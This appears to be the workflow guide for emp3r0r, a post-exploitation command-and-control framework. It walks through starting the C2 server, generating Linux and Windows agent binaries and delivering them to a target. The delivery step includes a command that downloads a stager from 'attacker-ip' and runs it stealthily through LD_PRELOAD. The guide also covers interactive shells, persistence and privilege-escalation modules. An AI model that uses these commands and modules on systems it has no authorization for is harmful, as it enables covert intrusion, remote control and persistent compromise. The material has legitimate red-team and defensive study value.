# emp3r0r Workflow

This guide outlines the typical workflow for using emp3r0r, from setting up the C2 server to managing agents.

## 1. Start the C2 Server

The C2 server is the central hub for managing agents.

```bash
# Start the C2 server
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

Then, in a new terminal window (or tmux pane), start the client console:

```bash
emp3r0r client --c2-port 12345 --server-wg-key 'key...' --c2-host your.domain.com
```

This will launch the console interface.

## 2. Generate an Agent

You need to generate an agent binary to run on the target machine.

```bash
# In the emp3r0r console
generate --type linux_executable --arch amd64
```

Common flags:

- `--type`: Payload type (e.g., `linux_executable`, `linux_so`, `windows_executable`, `windows_dll`). Default: `linux_executable`.
- `--arch`: Target architecture (e.g., `amd64`, `386`, `arm64`). Default: `amd64`.
- `--cc`: C2 server address (automatically detected from certificate).

The generated agent will be saved in the `emp3r0r-data/agent` directory.

## 3. (Optional) Set up a Stager

If you want to deliver the agent via a small stager payload:

1.  **Start a Listener**: Run the standalone listener tool `emp3r0r-listener`.
    - See [Listener](Listener.md) for details.
2.  **Configure Stager**: Use the `stager` module to generate a stager binary.
    - See [Linux Stager](Linux-Stager.md) for details.

## 4. Deploy to Target

Transfer the agent (or stager) to the target machine. You can use `scp`, `curl`, `wget`, or any other method.

### Execution

If you are using a **stager** (recommended for stealth), especially a shared object (`.so`):

```bash
# On target machine
wget http://attacker-ip:8000/stager.so
# Execute via LD_PRELOAD (stealthy)
LD_PRELOAD=./stager.so ls
```

If you are using a standalone executable:

```bash
chmod +x agent
./agent
```

## 5. Manage Agents

Once the agent runs, it will connect back to the C2 server. You will see a notification in the console.

```bash
# List connected agents
ls_targets

# Select an agent to interact with
target <agent_id>
# or
target <agent_tag>
```

## 6. Post-Exploitation

After selecting an agent, you can use various modules to perform tasks.

```bash
# List available modules
ls_modules

# Use a module
use <module_name>

# Set module options
set <option> <value>

# Run the module
run
```

### Common Tasks

- **File Management**: Use `ls`, `cd`, `cp`, `mv`, `rm`, `get`, `put` commands directly in the console.
- **Shell Access**: Use the `interactive_shell` module for a fully interactive shell.
- **Persistence**: Use the `get_persistence` module.
- **Privilege Escalation**: Use the `lpe_suggest` module.
